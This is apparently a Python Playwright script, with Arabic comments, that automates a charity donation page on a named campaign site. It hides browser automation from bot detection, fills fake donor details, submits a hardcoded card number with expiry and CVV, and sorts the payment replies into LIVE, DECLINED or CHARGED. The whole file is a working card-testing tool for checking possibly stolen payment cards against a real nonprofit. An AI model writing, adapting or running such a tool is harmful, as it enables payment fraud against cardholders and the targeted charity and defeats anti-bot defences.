import json
import random
import re
import sys
from playwright.sync_api import sync_playwright

sys.stdout.reconfigure(line_buffering=True)

BASE = "https://supportesd.org"
CAMPAIGN_ID = "esdallas-TEF-campaign"
USER_AGENT = "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36"


def check_card(card, playwright):
    browser = playwright.chromium.launch(
        headless=True,
        args=["--no-sandbox", "--disable-dev-shm-usage", "--disable-blink-features=AutomationControlled"],
    )
    context = browser.new_context(
        user_agent=USER_AGENT,
        viewport={"width": 390, "height": 844},
        locale="en-US",
    )
    context.add_init_script("""
        Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
        window.chrome = {runtime: {}};
    """)
    page = context.new_page()

    # ─── Capture GraphQL responses ───
    graphql_responses = []

    def on_response(resp):
        if "graph_ql" in resp.url:
            try:
                body = resp.text()
                if "createPayment" in body or "saveCheckoutSession" in body:
                    graphql_responses.append(body)
            except:
                pass

    page.on("response", on_response)

    result = {"status": "ERROR", "message": "No response captured"}

    try:
        # 1) افتح الصفحة
        print(f"[+] Opening page...")
        page.goto(f"{BASE}/campaigns/{CAMPAIGN_ID}/give/step-3", wait_until="networkidle", timeout=60000)
        page.wait_for_timeout(5000)

        # 2) املأ الفورم
        print("[+] Filling form...")
        email = f"wafa{random.randint(1000, 9999)}@gmail.com"

        # Email
        for sel in ['input[type="email"]', 'input[name*="email" i]', 'input[placeholder*="email" i]']:
            try:
                if page.locator(sel).count() > 0:
                    page.fill(sel, email, timeout=5000)
                    break
            except:
                pass

        # First Name
        for sel in ['input[name*="first" i]', 'input[placeholder*="First" i]']:
            try:
                if page.locator(sel).count() > 0:
                    page.fill(sel, "Wafa", timeout=5000)
                    break
            except:
                pass

        # Last Name
        for sel in ['input[name*="last" i]', 'input[placeholder*="Last" i]']:
            try:
                if page.locator(sel).count() > 0:
                    page.fill(sel, "Bro", timeout=5000)
                    break
            except:
                pass

        # Address
        for sel in ['input[name*="address" i]', 'input[placeholder*="Address" i]']:
            try:
                if page.locator(sel).count() > 0:
                    page.fill(sel, "W35", timeout=5000)
                    break
            except:
                pass

        # City
        for sel in ['input[name*="city" i]', 'input[placeholder*="City" i]']:
            try:
                if page.locator(sel).count() > 0:
                    page.fill(sel, "Los Angeles", timeout=5000)
                    break
            except:
                pass

        # State
        for sel in ['select[name*="state" i]', 'select[placeholder*="State" i]']:
            try:
                if page.locator(sel).count() > 0:
                    page.select_option(sel, "CA", timeout=5000)
                    break
            except:
                pass

        # Zip
        for sel in ['input[name*="zip" i]', 'input[placeholder*="Zip" i]', 'input[name*="postal" i]']:
            try:
                if page.locator(sel).count() > 0:
                    page.fill(sel, "90011", timeout=5000)
                    break
            except:
                pass

        # 3) املأ الكارت
        print("[+] Filling card...")
        exp = f"{card['month']}{card['year'][-2:]}"

        try:
            # Card number
            card_frame = page.frame_locator('iframe[title*="Secure card number"]')
            card_frame.locator('input').fill(card["number"], timeout=15000)
        except Exception as e:
            print(f"[!] Card number error: {e}")

        try:
            # Expiry
            exp_frame = page.frame_locator('iframe[title*="Secure expiration"]')
            exp_frame.locator('input').fill(exp, timeout=15000)
        except Exception as e:
            print(f"[!] Expiry error: {e}")

        try:
            # CVV
            cvc_frame = page.frame_locator('iframe[title*="Secure CVC"]')
            cvc_frame.locator('input').fill(card["cvv"], timeout=15000)
        except Exception as e:
            print(f"[!] CVV error: {e}")

        # 4) اضغط Donate
        print("[+] Clicking Donate...")
        try:
            donate_btn = page.locator('button:has-text("DONATE NOW"), button:has-text("Donate Now")').last
            if donate_btn.count() > 0:
                donate_btn.click(timeout=10000)
        except Exception as e:
            print(f"[!] Donate click error: {e}")

        # 5) استنى الـ GraphQL response
        print("[+] Waiting for GraphQL response...")
        page.wait_for_timeout(25000)

        # 6) صنف من الـ GraphQL
        if graphql_responses:
            print(f"\n[+] Captured {len(graphql_responses)} GraphQL responses")
            for i, resp in enumerate(graphql_responses):
                print(f"\n--- Response {i+1} ---")
                print(resp[:1000])

            # ابحث عن createPayment response
            for resp in reversed(graphql_responses):
                if "createPayment" in resp:
                    print(f"\n[+] createPayment response: {resp[:1000]}")

                    if "insufficient" in resp.lower():
                        result = {"status": "LIVE", "message": resp[:300]}
                    elif "declined" in resp.lower() or "try_again_later" in resp.lower() or "card_declined" in resp.lower():
                        result = {"status": "DECLINED", "message": resp[:300]}
                    elif "paymentId" in resp or "webConfirmationPath" in resp:
                        result = {"status": "CHARGED", "message": resp[:300]}
                    else:
                        result = {"status": "DECLINED", "message": resp[:300]}
                    break
        else:
            print("[!] No GraphQL response captured")
            result = {"status": "ERROR", "message": "No GraphQL response"}

    except Exception as e:
        result = {"status": "ERROR", "message": f"Exception: {str(e)[:200]}"}
    finally:
        browser.close()

    return result


def main():
    cards = [
        {"number": "5143773319207386", "month": "03", "year": "2028", "cvv": "287"},
    ]

    with sync_playwright() as playwright:
        for card in cards:
            print(f"\n{'='*60}")
            print(f"[*] Checking: {card['number'][:6]}...{card['number'][-4:]}")
            print(f"{'='*60}")
            result = check_card(card, playwright)
            print(f"\n[+] FINAL: {result}")
            if result["status"] == "CHARGED":
                break


if __name__ == "__main__":
    main()
